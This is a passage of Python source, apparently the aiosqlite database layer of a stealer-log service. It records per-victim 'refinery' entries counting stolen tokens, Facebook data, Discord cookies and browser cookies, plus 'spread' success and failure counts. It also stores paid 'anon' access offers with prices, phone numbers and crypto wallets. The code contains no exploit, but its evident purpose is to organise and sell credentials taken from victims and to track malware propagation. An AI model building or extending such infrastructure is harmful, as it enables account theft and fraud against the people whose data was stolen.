            "discord_cookies, cookies, spread_sent, spread_failed, created) "
            "VALUES(?,?,?,?,?,?,?,?,?,?,?)",
            (
                int(log_id),
                int(owner),
                host[:128],
                user[:128],
                int(tokens),
                int(facebook),
                int(discord_cookies),
                int(cookies),
                int(spread_sent),
                int(spread_failed),
                int(time.time()),
            ),
        )
        await self.db.commit()
        row_id = int(cursor.lastrowid or 0)
        await cursor.close()
        return row_id

    async def list_refinery(self, owner: int, limit: int = 5) -> list[aiosqlite.Row]:
        return await self.fetchall(
            "SELECT * FROM refinery WHERE owner = ? "
            "ORDER BY created DESC, id DESC LIMIT ?",
            (int(owner), int(limit)),
        )

    # Anon offers -------------------------------------------------------------

    async def add_anon_offer(
        self,
        user_id: int,
        username: str,
        full_name: str,
        status: str,
        lang: str,
        price: str,
        number: str,
        wallet: str,
    ) -> int:
        cursor = await self.db.execute(
            "INSERT INTO anon_offers(user_id, username, full_name, status, lang, "
            "price, number, wallet, created) VALUES(?,?,?,?,?,?,?,?,?)",
            (
                int(user_id),
                username[:128],
                full_name[:256],
                status[:16],
                lang[:8],
                price[:32],
                number[:128],
                wallet[:128],
                int(time.time()),
            ),
        )
        await self.db.commit()
        row_id = int(cursor.lastrowid or 0)
        await cursor.close()
        return row_id

    async def last_anon_offer(self, user_id: int) -> aiosqlite.Row | None:
        return await self.fetchone(
            "SELECT * FROM anon_offers WHERE user_id = ? "
            "ORDER BY created DESC, id DESC LIMIT 1",
            (int(user_id),),
        )

    async def has_anon_access(self, user_id: int) -> bool:
        """A purchased Anon: the offer was accepted at least once."""
        row = await self.fetchone(
            "SELECT 1 AS ok FROM anon_offers WHERE user_id = ? AND status = 'accepted' LIMIT 1",
            (int(user_id),),
        )
        return row is not None

    async def get_anon_settings(self, user_id: int) -> aiosqlite.Row | None:
        return await self.fetchone(
            "SELECT * FROM anon_settings WHERE user_id = ?", (int(user_id),)
        )

    async def set_anon_setting(self, user_id: int, field: str, value: str) -> None:
        if field not in ("wallet", "lang", "price", "number"):
            raise ValueError(f"unknown anon setting: {field!r}")
        await self.execute(
            f"INSERT INTO anon_settings(user_id, {field}, updated) VALUES(?, ?, ?) "
            f"ON CONFLICT(user_id) DO UPDATE SET {field} = excluded.{field}, "
            f"updated = excluded.updated",
            (int(user_id), value[:128], int(time.time())),
        )


